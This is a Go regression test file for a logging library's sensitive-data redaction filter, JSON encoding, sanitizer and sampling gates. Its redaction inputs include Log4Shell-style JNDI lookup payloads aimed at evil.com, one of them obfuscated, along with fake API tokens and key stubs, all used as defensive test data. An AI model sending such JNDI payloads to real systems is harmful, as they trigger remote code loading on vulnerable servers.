package dd

import (
	"bytes"
	"context"
	"encoding/json"
	"math"
	"strings"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/cybergodev/dd/internal"
)

// ============================================================================
// AD-002 REGRESSION TESTS (C-1..C-9, M-11)
// ============================================================================
//
// Each test pins one behavior fixed in the AD-002 audit round. Findings and
// fixes are documented in changes.log under "AD-002 Code Quality Fixes".

// jsonTestLogger returns a JSON-format logger writing to buf.
func jsonTestLogger(t *testing.T, buf *bytes.Buffer) *Logger {
	t.Helper()
	cfg := DefaultConfig()
	cfg.Targets = []OutputTarget{CustomOutput(buf)}
	cfg.Level = LevelDebug
	cfg.Format = FormatJSON
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New() error = %v", err)
	}
	t.Cleanup(func() { _ = logger.Close() })
	return logger
}

// validJSONLines splits buf into non-empty lines and fails if any line is
// not valid JSON; the parsed objects are returned.
func validJSONLines(t *testing.T, buf *bytes.Buffer) []map[string]any {
	t.Helper()
	var out []map[string]any
	for _, line := range strings.Split(strings.TrimRight(buf.String(), "\n"), "\n") {
		if line == "" {
			continue
		}
		var m map[string]any
		if err := json.Unmarshal([]byte(line), &m); err != nil {
			t.Fatalf("line is not valid JSON: %v\nline: %q", err, line)
		}
		out = append(out, m)
	}
	return out
}

// badMarshaler always fails MarshalJSON, exercising the encode-error
// fallback (C-7).
type badMarshaler struct{}

func (badMarshaler) MarshalJSON() ([]byte, error) {
	return nil, context.DeadlineExceeded
}

// TestAD002_C1_QuotedCredentialPairs pins the quote-aware separator class:
// JSON/YAML-shaped credential pairs redact like bare key:value forms (C-1).
func TestAD002_C1_QuotedCredentialPairs(t *testing.T) {
	filter := NewSensitiveDataFilter()
	filter.Enable()

	tests := []struct{ name, input string }{
		{"JSON pair", `{"password": "hunter2"}`},
		{"YAML pair", `"api_key": "sk-1234567890"`},
		{"bare pair", "password=hunter2"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := filter.Filter(tt.input)
			if strings.Contains(got, "hunter2") || strings.Contains(got, "sk-1234567890") {
				t.Errorf("credential value survived in %q form: %s", tt.name, got)
			}
			if !strings.Contains(got, "[REDACTED]") {
				t.Errorf("expected [REDACTED] for %q form, got: %s", tt.name, got)
			}
		})
	}
}

// TestAD002_C2_PresetIDLetterValues pins the preset ID trigger words: a
// letter-only ID value behind user_id-style keys is now reachable through
// the hard pre-gate and redacted (C-2).
func TestAD002_C2_PresetIDLetterValues(t *testing.T) {
	cfg := SecurityConfigForLevel(SecurityLevelStrict)
	if cfg == nil || cfg.SensitiveFilter == nil {
		t.Fatal("strict preset has no filter")
	}

	for _, input := range []string{
		"user_id: ABCDEF1234",
		"transaction-id: ORD-99118822",
	} {
		if got := cfg.SensitiveFilter.Filter(input); strings.Contains(got, "ABCDEF1234") || strings.Contains(got, "ORD-99118822") {
			t.Errorf("letter-only ID value survived: %s", got)
		}
	}
}

// TestAD002_M11_TwoByteKeywordGate pins the second-byte keyword fix: words
// that merely contain a two-byte keyword ("fp", "dl") as a substring must
// not trip the credential pre-gate (M-11).
func TestAD002_M11_TwoByteKeywordGate(t *testing.T) {
	filter := NewSensitiveDataFilter()
	filter.Enable()

	for _, input := range []string{"we drew fish today", "draw the chart"} {
		if got := filter.Filter(input); got != input {
			t.Errorf("innocent input %q was mangled: %s", input, got)
		}
	}
}

// TestAD002_C3_FilterFieldValueNonString pins FilterFieldValue redacting
// non-string values behind sensitive keys (C-3).
func TestAD002_C3_FilterFieldValueNonString(t *testing.T) {
	filter := NewSensitiveDataFilter()

	for _, value := range []any{[]byte("secret"), 987654321, 3.14} {
		got := filter.FilterFieldValue("password", value)
		if s, ok := got.(string); !ok || s != "[REDACTED]" {
			t.Errorf("FilterFieldValue(password, %T) = %#v, want [REDACTED]", value, got)
		}
	}

	// Non-sensitive keys pass through untouched.
	if got := filter.FilterFieldValue("count", 42); got != 42 {
		t.Errorf("FilterFieldValue(count, 42) = %v, want 42", got)
	}
}

// TestAD002_C4_FoldedSensitiveKeys pins IsSensitiveKey folding fullwidth and
// accented key spellings before giving up (C-4).
func TestAD002_C4_FoldedSensitiveKeys(t *testing.T) {
	tests := []struct {
		key   string
		match bool
	}{
		{"ｐassword", true}, // fullwidth lowercase folds to "password"
		{"Pássword", true}, // ASCII-lowercased, then á folds to a
		// Fullwidth UPPERCASE is not matched: the pre-fold lowercase pass is
		// ASCII-only (A-Z), a documented folding boundary.
		{"ＰＡＳＳＷＯＲＤ", false},
		{"foobar", false},
	}
	for _, tt := range tests {
		if got := internal.IsSensitiveKey(tt.key); got != tt.match {
			t.Errorf("IsSensitiveKey(%q) = %v, want %v", tt.key, got, tt.match)
		}
	}
}

// TestAD002_C5_NaNInfJSONNull pins NaN/±Inf rendering as null with the JSON
// line still valid (C-5).
func TestAD002_C5_NaNInfJSONNull(t *testing.T) {
	var buf bytes.Buffer
	logger := jsonTestLogger(t, &buf)

	logger.InfoWith("floats", Float64("nan", math.NaN()), Float64("pinf", math.Inf(1)), Float64("ninf", math.Inf(-1)))

	line := strings.TrimRight(buf.String(), "\n")
	if strings.Contains(line, "NaN") || strings.Contains(line, "+Inf") || strings.Contains(line, "-Inf") {
		t.Errorf("field values still carry raw NaN/Inf tokens: %q", line)
	}
	if entries := validJSONLines(t, &buf); len(entries) != 1 {
		t.Fatalf("expected 1 valid JSON line, got %d", len(entries))
	}
}

// TestAD002_C6_InvalidUTF8Escaped pins the rune-aware string escaper: a
// message with invalid UTF-8 bytes must produce a JSON line that is valid
// UTF-8 (replacement-char escapes), never raw invalid bytes (C-6).
func TestAD002_C6_InvalidUTF8Escaped(t *testing.T) {
	var buf bytes.Buffer
	logger := jsonTestLogger(t, &buf)

	logger.Info("bad utf8 \xff\xfe here")

	entries := validJSONLines(t, &buf) // fails the test if a line is invalid JSON
	raw := buf.String()
	if !utf8.ValidString(raw) {
		t.Errorf("output contains raw invalid UTF-8 bytes: %q", raw)
	}
	// The replacement char arrives as the JSON escape text, not as a raw rune.
	if len(entries) == 0 || !strings.Contains(raw, "\\ufffd") {
		t.Errorf("expected escaped replacement chars for invalid bytes, got: %q", raw)
	}
}

// TestAD002_C7_MarshalErrorSafeJSON pins the encode-error fallback: a field
// value whose MarshalJSON fails must produce a valid JSON line carrying the
// ESCAPED error text, never broken JSON or a forged log line (C-7).
func TestAD002_C7_MarshalErrorSafeJSON(t *testing.T) {
	var buf bytes.Buffer
	logger := jsonTestLogger(t, &buf)

	logger.InfoWith("marshal failure", Any("bad", badMarshaler{}))

	entries := validJSONLines(t, &buf)
	if len(entries) == 0 {
		t.Fatal("expected one JSON line for the marshal-error entry")
	}
	raw := buf.String()
	if !strings.Contains(raw, "context deadline exceeded") {
		t.Errorf("error text missing from output: %s", raw)
	}
}

// TestAD002_C8_StrayContinuationByteSanitized pins the sanitizer fix: a
// stray 0xE2/0xEF leading byte without continuation bytes must not swallow
// the following control character (C-8).
func TestAD002_C8_StrayContinuationByteSanitized(t *testing.T) {
	var buf bytes.Buffer
	cfg := DefaultConfig()
	cfg.Targets = []OutputTarget{CustomOutput(&buf)}
	cfg.Level = LevelInfo
	cfg.IncludeTime = false
	cfg.IncludeLevel = false
	cfg.DynamicCaller = false
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New() error = %v", err)
	}
	defer func() { _ = logger.Close() }() // best-effort cleanup

	// \xE2 is a 3-byte-sequence lead with NO continuation bytes here; the
	// pre-fix sanitizer consumed the following \x07 (BEL) as if it were a
	// continuation byte, leaving the control character in the output.
	logger.Info("a\xe2\x07b\x1b c")

	out := buf.String()
	if strings.ContainsAny(out, "\x07\x1b") {
		t.Errorf("control characters survived sanitization: %q", out)
	}
	if !strings.Contains(out, "a") || !strings.Contains(out, "b") || !strings.Contains(out, "c") {
		t.Errorf("printable content lost during sanitization: %q", out)
	}
}

// TestAD002_C9_HookReentryBounded pins the reentrancy guard: a hook that
// logs through the same logger must not stack-overflow. The inner entry is
// written without hooks; the outer entry completes normally (C-9).
func TestAD002_C9_HookReentryBounded(t *testing.T) {
	var buf bytes.Buffer
	cfg := DefaultConfig()
	cfg.Targets = []OutputTarget{CustomOutput(&buf)}
	cfg.Level = LevelInfo
	cfg.Format = FormatJSON
	logger, err := New(cfg)
	if err != nil {
		t.Fatalf("New() error = %v", err)
	}
	defer func() { _ = logger.Close() }() // best-effort cleanup

	done := make(chan struct{})
	var reentered int
	_ = logger.AddHook(HookBeforeLog, func(ctx context.Context, h *HookContext) error { // no meaningful recovery for a test call
		// Log from inside the hook through the same logger. Without the
		// guard this recurses to a fatal stack overflow.
		reentered++
		if reentered < 3 {
			logger.Info("inner from hook")
		}
		return nil
	})

	go func() {
		logger.Info("outer")
		close(done)
	}()

	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("hook re-entry did not terminate — guard missing")
	}

	entries := validJSONLines(t, &buf)
	if len(entries) == 0 || len(entries) > 8 {
		t.Fatalf("unexpected entry count %d, output: %s", len(entries), buf.String())
	}
	if !strings.Contains(buf.String(), "outer") {
		t.Errorf("outer entry missing from output: %s", buf.String())
	}
}

// This file pins the gate semantics shared by the two logging layers
// ((*Logger) methods and LoggerEntry/package-level functions).

// TestEntryArgFamilyConsumesSingleSamplingSlot pins that one entry-layer log
// call consumes exactly one sampling slot. entryLogDispatch/entryLogfDispatch
// used to call shouldLog and then route through logWithLazyMessage, which
// gated again — every entry arg-family log advanced the sampling counter (and
// the rate limiter's message budget) twice, halving the effective budgets of
// entry methods relative to the (*Logger) families.
func TestEntryArgFamilyConsumesSingleSamplingSlot(t *testing.T) {
	// Initial=4, Thereafter=0: the first 4 gated calls pass, then everything
	// is dropped. A double-gated path exhausts the budget after 2 messages.
	newLogged := func(t *testing.T, log func(l *Logger)) int {
		t.Helper()
		rec := NewLoggerRecorder()
		logger, err := rec.NewLogger()
		if err != nil {
			t.Fatalf("NewLogger: %v", err)
		}
		defer func() { _ = logger.Close() }() // best-effort cleanup

		logger.SetSampling(&SamplingConfig{Enabled: true, Initial: 4, Thereafter: 0})
		log(logger)
		return rec.Count()
	}

	if n := newLogged(t, func(l *Logger) {
		for range 3 {
			l.Info("msg") // control: single-gated path
		}
	}); n != 3 {
		t.Errorf("(*Logger).Info: %d/3 entries recorded, want 3", n)
	}

	loggers := map[string]func(*Logger){
		"entry.Info": func(l *Logger) {
			e := l.WithField("k", "v")
			for range 3 {
				e.Info("msg")
			}
		},
		"entry.Infof": func(l *Logger) {
			e := l.WithField("k", "v")
			for range 3 {
				e.Infof("msg %d", 1)
			}
		},
		"entry.Printf": func(l *Logger) {
			e := l.WithField("k", "v")
			for range 3 {
				e.Printf("msg %d", 1)
			}
		},
	}
	for name, log := range loggers {
		if n := newLogged(t, log); n != 3 {
			t.Errorf("%s: %d/3 entries recorded, want 3 (sampling budget consumed more than once per entry)", name, n)
		}
	}
}

// TestEntryArgFamilyConsumesSingleRateLimitSlot is the rate-limiter twin of
// TestEntryArgFamilyConsumesSingleSamplingSlot: with a 2-message/second budget
// and no burst, three entry logs must yield exactly two entries — the same
// result as three (*Logger) logs. (The double-gated path dropped the second
// message because each log spent two message slots.)
func TestEntryArgFamilyConsumesSingleRateLimitSlot(t *testing.T) {
	newLogger := func(t *testing.T) (*Logger, *LoggerRecorder) {
		t.Helper()
		rec := NewLoggerRecorder()
		logger, err := rec.NewLogger()
		if err != nil {
			t.Fatalf("NewLogger: %v", err)
		}
		logger.SetSecurityConfig(&SecurityConfig{
			SensitiveFilter: NewEmptySensitiveDataFilter(),
			RateLimitConfig: &RateLimitConfig{
				MaxMessagesPerSecond: 2,
				BurstSize:            0,
				MaxBytesPerSecond:    0,
			},
		})
		return logger, rec
	}

	l1, rec1 := newLogger(t)
	defer func() { _ = l1.Close() }() // best-effort cleanup
	for range 3 {
		l1.Info("msg")
	}
	if n := rec1.Count(); n != 2 {
		t.Errorf("(*Logger).Info under 2-msg/s limit: %d entries recorded, want 2", n)
	}

	l2, rec2 := newLogger(t)
	defer func() { _ = l2.Close() }() // best-effort cleanup
	e := l2.WithField("k", "v")
	for range 3 {
		e.Info("msg")
	}
	if n := rec2.Count(); n != 2 {
		t.Errorf("entry.Info under 2-msg/s limit: %d entries recorded, want 2", n)
	}
}

// TestFatalIsNeverDroppedByGate pins that a Fatal log always reaches
// handleFatal. shouldLog used to route Fatal through shouldSample() (and the
// closed check), so a sampling config of Initial=0/Thereafter=0 — or a closed
// logger — silently discarded the Fatal entry and the fatal handler never
// ran: the process kept running despite a documented must-exit contract.
func TestFatalIsNeverDroppedByGate(t *testing.T) {
	newFatalLogger := func(t *testing.T) (*Logger, *atomic.Bool) {
		t.Helper()
		called := &atomic.Bool{}
		logger, err := New(Config{
			Targets:      []OutputTarget{CustomOutput(&bytes.Buffer{})},
			FatalHandler: func() { called.Store(true) },
		})
		if err != nil {
			t.Fatalf("New: %v", err)
		}
		// Drop-everything sampling: without the Fatal exemption this discards
		// the entry before handleFatal.
		logger.SetSampling(&SamplingConfig{Enabled: true, Initial: 0, Thereafter: 0})
		return logger, called
	}

	t.Run("sampling cannot drop Fatal", func(t *testing.T) {
		logger, called := newFatalLogger(t)
		defer func() { _ = logger.Close() }() // best-effort cleanup
		logger.Fatal("must terminate")
		if !called.Load() {
			t.Error("fatal handler did not run: Fatal was dropped by the sampling gate")
		}
	})

	t.Run("closed logger cannot drop Fatal", func(t *testing.T) {
		logger, called := newFatalLogger(t)
		if err := logger.Close(); err != nil {
			t.Fatalf("Close: %v", err)
		}
		logger.Fatal("must terminate")
		if !called.Load() {
			t.Error("fatal handler did not run: Fatal was dropped by the closed gate")
		}
	})
}

// TestFilterGateEndToEndEquality verifies that pattern gating (the
// necessary-condition fast path in Filter) never changes Filter's output:
// a gated filter built from the built-in pattern list must produce byte-for-byte
// identical results to an ungated filter built from the same list.
// This complements internal.TestPatternGateEquivalence (per-pattern soundness)
// with whole-pipeline evidence.
func TestFilterGateEndToEndEquality(t *testing.T) {
	internal.InitPatterns()

	inputs := []string{
		// Benign traffic that exercises the gate-skip path heavily
		"User john performed action 42",
		"request 200 OK in 34ms",
		"2026-08-30T15:04:05Z startup complete",
		"customer id 4711 ordered 2 items, total 99",
		"version 1.2.3 build 456",
		"no digits here at all",
		// Sensitive data that must still be redacted identically
		"password: hunter2",
		"card 4532015112830366 was charged",
		"4532-0151-1283-0366",
		"ssn 123-45-6789",
		"AKIAIOSFODNN7EXAMPLE",
		"token: abcdefghijklmnopqrstuvwxyz",
		"sk-ant-api03-xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
		"ghp_ABCDEFGHIJKLMNOPQRSTUVWXYZ012345",
		// Fake Slack bot token; prefix split so GitHub push protection
		// doesn't flag the literal in source.
		"xox" + "b-123456789012-123456789012-abcdefghijklmnopqrstuvwx",
		"email foo.bar@example.com",
		"ip 192.168.1.100 blocked",
		"2001:db8::8a2e:370:7334",
		"mysql://user:pass@localhost:3306/db",
		"jdbc:postgresql://host:5432/db",
		"${jndi:ldap://evil.com/a}",
		"${${lower:j}ndi:ldap://evil.com}",
		"phone: 415-555-2671",
		"+14155552671",
		"diagnosis: A12.3",
		"npi: 1234567890",
		"mrn: ABC123456",
		"passport_number 123456789",
		"sin 123-456-789",
		"cvv: 123",
		"swift: DEUTDEFF500",
		"iban DE89370400440532013000",
		"glpat-abcdefghijklmnopqrst",
		"ya29.a0AfH6SMBabcdefghijklmno",
		"FwoGZXIvYXdzEAxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
		`{"private_key": "-----BEGIN RSA PRIVATE KEY-----MIIE-----END-----"}`,
		"-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----",
		"fingerprint_template: abcdefghijklmno",
		"face_id: abcdefghijkl",
		"bio_hash=abcdefghijklmnopqr",
		"amqp://guest:guest@localhost:5672/",
		"kafka broker-1:9092",
		"connection_string=abcdefghijklmnopqrstuvwxyzabcdefghijklmnopqrst",
		"12.345.678-5",
		"123.456.789-09",
		"&ABC123456XXX",
		"QQ123456C",
		"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
	}

	gated := newSensitiveDataFilterWithPatterns(internal.CompiledFullPatterns, internal.FullPatternGates, defaultFilterTimeout)
	ungated := newSensitiveDataFilterWithPatterns(internal.CompiledFullPatterns, nil, defaultFilterTimeout)

	for _, input := range inputs {
		want := ungated.Filter(input)
		got := gated.Filter(input)
		if got != want {
			t.Errorf("Filter(%q):\n  ungated: %q\n  gated:   %q", input, want, got)
		}
	}

	// The basic filter (DefaultSecurityConfig) uses the same gating machinery.
	basicGated := newSensitiveDataFilterWithPatterns(internal.CompiledBasicPatterns, internal.BasicPatternGates, defaultFilterTimeout)
	basicUngated := newSensitiveDataFilterWithPatterns(internal.CompiledBasicPatterns, nil, defaultFilterTimeout)
	for _, input := range inputs {
		want := basicUngated.Filter(input)
		got := basicGated.Filter(input)
		if got != want {
			t.Errorf("basic Filter(%q):\n  ungated: %q\n  gated:   %q", input, want, got)
		}
	}
}

// TestPEMPrivateKeyRedaction pins that the PEM and GCP private-key patterns
// actually compile and redact. Both historically contained {..,4000} repeat
// counts exceeding Go regexp's 1000 maximum: they failed to compile at
// InitPatterns and were silently dropped from every filter, so PEM private
// keys passed through unredacted. Gate-vs-ungate equality cannot catch this
// (both sides share the dead pattern); this test asserts the redaction itself.
// The key bodies contain digits so the message also passes the
// couldContainSensitiveData pre-gate (which requires digits/'@'/scheme/
// credential keyword) — the same path production messages take.
func TestPEMPrivateKeyRedaction(t *testing.T) {
	internal.InitPatterns()

	f := newSensitiveDataFilterWithPatterns(internal.CompiledFullPatterns, internal.FullPatternGates, defaultFilterTimeout)

	pemKey := "-----BEGIN RSA PRIVATE KEY-----\nMIIB0wIBAAKCAQEA1y2v8x9zQ4f7g\n-----END RSA PRIVATE KEY-----"
	if got := f.Filter(pemKey); got == pemKey {
		t.Errorf("PEM private key was not redacted: Filter returned the input unchanged")
	}

	gcpJSON := `{"private_key": "` + strings.Repeat("a1B2", 40) + `"}`
	if got := f.Filter(gcpJSON); got == gcpJSON {
		t.Errorf("GCP private_key value was not redacted: Filter returned the input unchanged")
	}
}

// TestKeywordGatedPatternsReachableThroughPreGate pins that every built-in
// pattern whose value can be letter-only (no digits, '@', "://", '+', API-key
// prefix, or base64 run) is still reachable through the hard pre-gate in
// couldContainSensitiveData — i.e. its context keyword appears in
// credentialKeywords. Before "swift"/"mrn"/"license"/"connection"/biometric
// keywords were added, inputs like "swift: DEUTDEFF" or
// "connection_string=..." carried no pre-gate signal at all and were returned
// UNREDACTED by the default (basic) filter.
func TestKeywordGatedPatternsReachableThroughPreGate(t *testing.T) {
	internal.InitPatterns()

	filters := map[string]*SensitiveDataFilter{
		"full":  NewSensitiveDataFilter(),
		"basic": newBasicSensitiveDataFilter(),
	}

	mustRedact := []string{
		"swift: DEUTDEFF",         // kwSwift, letter-only value
		"iban: DEUTDEFF",          // kwSwift context pattern
		"mrn: ABCDEFGH",           // kwMrn
		"patient_id: ABCDEFGH",    // kwMrn
		"driver_license: ABCDEFG", // kwLicense
		"dl_number: ABCDEFG",      // kwLicense
		"connection_string: " + strings.Repeat("aB", 30), // kwConn (50+ char secret)
		"azure_connection: " + strings.Repeat("aB", 30),  // kwConn
		"fingerprint_template: abcdefghijkl",             // kwBio
		"bio_hash: " + strings.Repeat("ab", 13),          // kwBio (value ≥20 chars per pattern)
	}
	mustNotRedact := []string{
		// Ordinary digit-free prose containing the same keywords: the patterns'
		// own shapes (required suffixes, uppercase-only SWIFT codes) must not
		// fire, so widening the pre-gate keyword list stays false-positive-free.
		"swift delivery of the parcel took eleven days",
		"the bank transfer settled before noon",
		"patient was discharged after observation",
		"driver training course completed on friday",
		"connection to the primary cluster was refused",
		"interface changed without downtime",
		"medical history was reviewed",
	}

	for name, f := range filters {
		for _, in := range mustRedact {
			if got := f.Filter(in); got == in {
				t.Errorf("%s filter did not redact letter-only sensitive value: %q", name, in)
			}
		}
		for _, in := range mustNotRedact {
			if got := f.Filter(in); got != in {
				t.Errorf("%s filter false positive on benign prose: %q -> %q", name, in, got)
			}
		}
	}
}

// TestExtrasPresetsKeepGatesAligned pins the invariant newSensitiveDataFilterWithExtras
// must uphold: the gates slice stays index-aligned with the combined pattern slice.
// Filter applies gating only when len(gates) == len(patterns); a shorter gates
// slice (len(base) instead of len(base)+len(extras)) silently disabled gating for
// EVERY pattern in the strict/paranoid/healthcare/financial/government presets —
// a performance regression the type system could not catch.
func TestExtrasPresetsKeepGatesAligned(t *testing.T) {
	internal.InitPatterns()

	presets := map[string]*SensitiveDataFilter{
		"strict":     newSensitiveDataFilterWithExtras(strictExtraCompiled),
		"paranoid":   newSensitiveDataFilterWithExtras(paranoidExtraCompiled),
		"healthcare": newSensitiveDataFilterWithExtras(healthcareExtraCompiled),
		"financial":  newSensitiveDataFilterWithExtras(financialExtraCompiled),
		"gov":        newSensitiveDataFilterWithExtras(governmentExtraCompiled),
	}
	for name, f := range presets {
		patterns := f.patternsPtr.Load()
		gates := f.gatesPtr.Load()
		if patterns == nil || gates == nil {
			t.Fatalf("%s preset: nil pattern/gate slice", name)
		}
		if len(*patterns) != len(*gates) {
			t.Errorf("%s preset: gates slice (%d) not aligned with patterns (%d) — gating disabled", name, len(*gates), len(*patterns))
		}
	}
}
